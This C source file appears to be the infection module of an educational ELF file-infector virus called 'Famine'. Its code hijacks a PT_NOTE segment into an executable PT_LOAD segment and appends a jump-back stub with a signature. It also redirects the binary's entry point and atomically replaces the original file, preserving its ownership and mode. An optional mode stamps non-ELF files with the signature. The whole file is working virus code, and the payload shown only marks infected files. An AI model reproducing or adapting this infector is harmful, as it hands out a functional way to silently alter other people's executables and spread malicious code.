#include "famine.h"

#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/file.h>
#include <sys/stat.h>
#include <unistd.h>

#define FAMINE_MAX_FILE_SIZE (256U * 1024U * 1024U)
#define FAMINE_TEMP_ATTEMPTS 128U

_Static_assert(sizeof(FAMINE_SIGNATURE) + 6 <= 256,
	"Famine signature does not fit in payload buffer");

static ssize_t	read_full(int fd, void *buf, size_t count)
{
	size_t	total;
	ssize_t	n;

	total = 0;
	while (total < count)
	{
		n = read(fd, (char *)buf + total, count - total);
		if (n < 0)
		{
			if (errno == EINTR)
				continue ;
			return (-1);
		}
		if (n == 0)
			break ;
		total += (size_t)n;
	}
	return ((ssize_t)total);
}

static ssize_t	write_full(int fd, const void *buf, size_t count)
{
	size_t	total;
	ssize_t	n;

	total = 0;
	while (total < count)
	{
		n = write(fd, (const char *)buf + total, count - total);
		if (n < 0)
		{
			if (errno == EINTR)
				continue ;
			return (-1);
		}
		if (n == 0)
			break ;
		total += (size_t)n;
	}
	return ((ssize_t)total);
}

static int	open_temp_at(int dirfd, char *name, size_t namesz)
{
	unsigned	attempt;

	attempt = 0;
	while (attempt < FAMINE_TEMP_ATTEMPTS)
	{
		int	fd;

		snprintf(name, namesz, ".famine.tmp.%u", attempt);
		fd = openat(dirfd, name, O_RDWR | O_CREAT | O_EXCL | O_CLOEXEC, 0600);
		if (fd >= 0)
			return (fd);
		if (errno != EEXIST)
			return (-1);
		attempt++;
	}
	return (-1);
}

static int	commit_bytes(int dirfd, const char *name, const struct stat *before,
			const unsigned char *buf, size_t size)
{
	char			temp_name[NAME_MAX + 16];
	int				temp_fd;
	struct stat		pinned;
	mode_t			mode;

	temp_fd = open_temp_at(dirfd, temp_name, sizeof(temp_name));
	if (temp_fd < 0)
		return (0);
	if (write_full(temp_fd, buf, size) != (ssize_t)size)
	{
		close(temp_fd);
		unlinkat(dirfd, temp_name, 0);
		return (0);
	}
	mode = before->st_mode & 07777;
	mode &= ~(S_ISUID | S_ISGID);
	if (fchmod(temp_fd, mode) != 0 || fchown(temp_fd, before->st_uid,
			before->st_gid) != 0)
	{
		close(temp_fd);
		unlinkat(dirfd, temp_name, 0);
		return (0);
	}
	if (fsync(temp_fd) != 0)
	{
		close(temp_fd);
		unlinkat(dirfd, temp_name, 0);
		return (0);
	}
	close(temp_fd);
	if (renameat2(dirfd, temp_name, dirfd, name, RENAME_EXCHANGE) != 0)
	{
		unlinkat(dirfd, temp_name, 0);
		return (0);
	}
	if (fstatat(dirfd, temp_name, &pinned, AT_SYMLINK_NOFOLLOW) != 0
		|| pinned.st_dev != before->st_dev || pinned.st_ino != before->st_ino
		|| pinned.st_size != before->st_size || pinned.st_mode != before->st_mode
		|| pinned.st_uid != before->st_uid || pinned.st_gid != before->st_gid)
	{
		renameat2(dirfd, temp_name, dirfd, name, RENAME_EXCHANGE);
		unlinkat(dirfd, temp_name, 0);
		return (0);
	}
	unlinkat(dirfd, temp_name, 0);
	return (1);
}

static size_t	build_payload(unsigned char *out, uint64_t new_vaddr,
			uint64_t orig_entry, int *fits)
{
	int64_t	rel;
	int32_t	rel32;

	rel = (int64_t)orig_entry - (int64_t)(new_vaddr + 5);
	if (rel < (int64_t)INT32_MIN || rel > (int64_t)INT32_MAX)
	{
		*fits = 0;
		return (0);
	}
	*fits = 1;
	rel32 = (int32_t)rel;
	out[0] = 0xE9;
	memcpy(out + 1, &rel32, sizeof(rel32));
	memcpy(out + 5, FAMINE_SIGNATURE, FAMINE_SIGNATURE_LEN);
	out[5 + FAMINE_SIGNATURE_LEN] = '\0';
	return (5 + FAMINE_SIGNATURE_LEN + 1);
}

static size_t	build_payload32(unsigned char *out, uint32_t new_vaddr,
			uint32_t orig_entry, int *fits)
{
	int32_t	rel;

	rel = (int32_t)((int64_t)orig_entry - (int64_t)(new_vaddr + 5));
	*fits = 1;
	out[0] = 0xE9;
	memcpy(out + 1, &rel, sizeof(rel));
	memcpy(out + 5, FAMINE_SIGNATURE, FAMINE_SIGNATURE_LEN);
	out[5 + FAMINE_SIGNATURE_LEN] = '\0';
	return (5 + FAMINE_SIGNATURE_LEN + 1);
}

static void	patch_phdr64(Elf64_Phdr *phdr, uint64_t new_offset,
			uint64_t new_vaddr, uint64_t payload_size)
{
	phdr->p_type = PT_LOAD;
	phdr->p_flags = PF_R | PF_X;
	phdr->p_offset = new_offset;
	phdr->p_vaddr = new_vaddr;
	phdr->p_paddr = new_vaddr;
	phdr->p_filesz = payload_size;
	phdr->p_memsz = payload_size;
	phdr->p_align = FAMINE_PAGE_SIZE;
}

static void	patch_phdr32(Elf32_Phdr *phdr, uint32_t new_offset,
			uint32_t new_vaddr, uint32_t payload_size)
{
	phdr->p_type = PT_LOAD;
	phdr->p_flags = PF_R | PF_X;
	phdr->p_offset = new_offset;
	phdr->p_vaddr = new_vaddr;
	phdr->p_paddr = new_vaddr;
	phdr->p_filesz = payload_size;
	phdr->p_memsz = payload_size;
	phdr->p_align = (Elf32_Word)FAMINE_PAGE_SIZE;
}

static int	infect_buffer64(unsigned char *buf, size_t file_size,
			unsigned char *payload, size_t *payload_size_out,
			uint64_t *orig_size_out)
{
	Elf64_Ehdr	*ehdr;
	Elf64_Phdr	*phdrs;
	size_t		note_idx;
	uint64_t	max_vaddr_end;
	uint64_t	new_offset;
	uint64_t	new_vaddr;
	size_t		payload_size;
	int			fits;

	if (!famine_elf64_is_supported(buf, file_size))
		return (-1);
	if (famine_elf64_already_signed(buf, file_size))
		return (1);
	if (!famine_elf64_find_note(buf, file_size, &note_idx, &max_vaddr_end))
		return (-1);
	ehdr = (Elf64_Ehdr *)buf;
	phdrs = (Elf64_Phdr *)(buf + ehdr->e_phoff);
	if (ehdr->e_entry > INT64_MAX
		|| max_vaddr_end > UINT64_MAX - FAMINE_VADDR_GAP - FAMINE_PAGE_SIZE)
		return (-1);
	new_offset = (uint64_t)file_size;
	new_vaddr = ((max_vaddr_end + FAMINE_VADDR_GAP) & ~(FAMINE_PAGE_SIZE - 1))
		| (new_offset & (FAMINE_PAGE_SIZE - 1));
	if (new_vaddr > INT64_MAX - 5)
		return (-1);
	payload_size = build_payload(payload, new_vaddr, ehdr->e_entry, &fits);
	if (!fits)
		return (-1);
	patch_phdr64(&phdrs[note_idx], new_offset, new_vaddr, payload_size);
	ehdr->e_entry = new_vaddr;
	*payload_size_out = payload_size;
	*orig_size_out = (uint64_t)file_size;
	return (0);
}

static int	infect_buffer32(unsigned char *buf, size_t file_size,
			unsigned char *payload, size_t *payload_size_out,
			uint64_t *orig_size_out)
{
	Elf32_Ehdr	*ehdr;
	Elf32_Phdr	*phdrs;
	size_t		note_idx;
	uint32_t	max_vaddr_end;
	uint32_t	new_offset;
	uint32_t	new_vaddr;
	size_t		payload_size;
	int			fits;

	if (!famine_elf32_is_supported(buf, file_size))
		return (-1);
	if (famine_elf32_already_signed(buf, file_size))
		return (1);
	if (!famine_elf32_find_note(buf, file_size, &note_idx, &max_vaddr_end))
		return (-1);
	ehdr = (Elf32_Ehdr *)buf;
	phdrs = (Elf32_Phdr *)(buf + ehdr->e_phoff);
	if (max_vaddr_end > UINT32_MAX - (uint32_t)FAMINE_VADDR_GAP
		- (uint32_t)FAMINE_PAGE_SIZE)
		return (-1);
	new_offset = (uint32_t)file_size;
	new_vaddr = ((max_vaddr_end + (uint32_t)FAMINE_VADDR_GAP)
			& ~((uint32_t)FAMINE_PAGE_SIZE - 1))
		| (new_offset & ((uint32_t)FAMINE_PAGE_SIZE - 1));
	payload_size = build_payload32(payload, new_vaddr, ehdr->e_entry, &fits);
	if (!fits)
		return (-1);
	patch_phdr32(&phdrs[note_idx], new_offset, new_vaddr,
		(uint32_t)payload_size);
	ehdr->e_entry = new_vaddr;
	*payload_size_out = payload_size;
	*orig_size_out = (uint64_t)file_size;
	return (0);
}

static int	infect_plain_buffer(unsigned char *buf, size_t file_size,
			size_t cap, size_t *new_size_out)
{
	size_t	extra;

	if (famine_elf64_is_supported(buf, file_size)
		|| famine_elf32_is_supported(buf, file_size))
		return (-1);
	if (memmem(buf, file_size, FAMINE_SIGNATURE, FAMINE_SIGNATURE_LEN))
		return (1);
	extra = FAMINE_SIGNATURE_LEN;
	if (file_size > 0 && buf[file_size - 1] != '\n')
		extra++;
	if (file_size + extra > cap)
		return (-1);
	if (file_size > 0 && buf[file_size - 1] != '\n')
		buf[file_size++] = '\n';
	memcpy(buf + file_size, FAMINE_SIGNATURE, FAMINE_SIGNATURE_LEN);
	file_size += FAMINE_SIGNATURE_LEN;
	*new_size_out = file_size;
	return (0);
}

static int	try_elf_infect(int dirfd, const char *name, struct stat *before,
			unsigned char *buf, unsigned char *payload, int is32)
{
	unsigned char	*out;
	size_t			payload_size;
	uint64_t		orig_size;
	size_t			total;
	int				rc;

	if (is32)
		rc = infect_buffer32(buf, (size_t)before->st_size, payload,
				&payload_size, &orig_size);
	else
		rc = infect_buffer64(buf, (size_t)before->st_size, payload,
				&payload_size, &orig_size);
	if (rc != 0)
		return (rc);
	total = (size_t)orig_size + payload_size;
	out = malloc(total);
	if (!out)
		return (-1);
	memcpy(out, buf, (size_t)orig_size);
	memcpy(out + orig_size, payload, payload_size);
	if (!commit_bytes(dirfd, name, before, out, total))
	{
		free(out);
		return (-1);
	}
	free(out);
	return (0);
}

int	famine_infect_at(int dirfd, const char *name)
{
	int				fd;
	struct stat		before;
	unsigned char	*buf;
	unsigned char	payload[256];
	size_t			new_size;
	int				rc;

	if (fstatat(dirfd, name, &before, AT_SYMLINK_NOFOLLOW) != 0
		|| !S_ISREG(before.st_mode) || before.st_size <= 0
		|| (uint64_t)before.st_size > FAMINE_MAX_FILE_SIZE)
		return (0);
	fd = openat(dirfd, name, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
	if (fd < 0)
		return (0);
	if (flock(fd, LOCK_EX | LOCK_NB) != 0)
	{
		close(fd);
		return (0);
	}
	buf = malloc((size_t)before.st_size);
	if (!buf)
	{
		close(fd);
		return (0);
	}
	if (read_full(fd, buf, (size_t)before.st_size) != before.st_size)
	{
		free(buf);
		close(fd);
		return (0);
	}
	close(fd);
	rc = try_elf_infect(dirfd, name, &before, buf, payload, 0);
	if (rc == 0)
	{
		free(buf);
		return (1);
	}
	rc = try_elf_infect(dirfd, name, &before, buf, payload, 1);
	if (rc == 0)
	{
		free(buf);
		return (1);
	}
	if (famine_bonus_enabled())
	{
		size_t	cap;

		cap = (size_t)before.st_size + FAMINE_SIGNATURE_LEN + 2;
		buf = realloc(buf, cap);
		if (!buf)
			return (0);
		rc = infect_plain_buffer(buf, (size_t)before.st_size, cap,
				&new_size);
		if (rc == 0)
		{
			if (!commit_bytes(dirfd, name, &before, buf, new_size))
			{
				free(buf);
				return (0);
			}
			free(buf);
			return (1);
		}
	}
	free(buf);
	return (0);
}
